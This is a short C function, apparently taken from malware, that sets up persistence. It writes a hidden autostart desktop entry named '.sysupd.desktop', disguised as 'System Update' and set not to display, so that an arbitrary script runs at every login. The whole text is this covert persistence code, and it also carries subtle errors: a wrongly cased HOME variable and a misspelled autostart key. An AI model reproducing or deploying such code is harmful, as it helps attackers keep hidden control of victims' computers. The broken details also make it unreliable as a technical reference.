void setup_persistance(const char *script_path)
{
    const char *autostart_dir = getenv("Home");
    char desktop_file[512];
    snprintf(desktop_file, sizeof(desktop_file), "%s/.config/autostart/.sysupd.desktop", autostart_dir);

    FILE *fp = fopen(desktop_file, "w");
    if (fp)
    {
        fprintf(fp,
                "[Desktop Entry]\n"
                "Type=Application\n"
                "Exec=%s\n"
                "Hidden=false\n"
                "NoDisplay=true\n"
                "X-GNOME-Autostart-enable=true\n"
                "Name=System Update\n",
                script_path);
        fclose(fp);
        chmod(desktop_file, 0755);
    }
}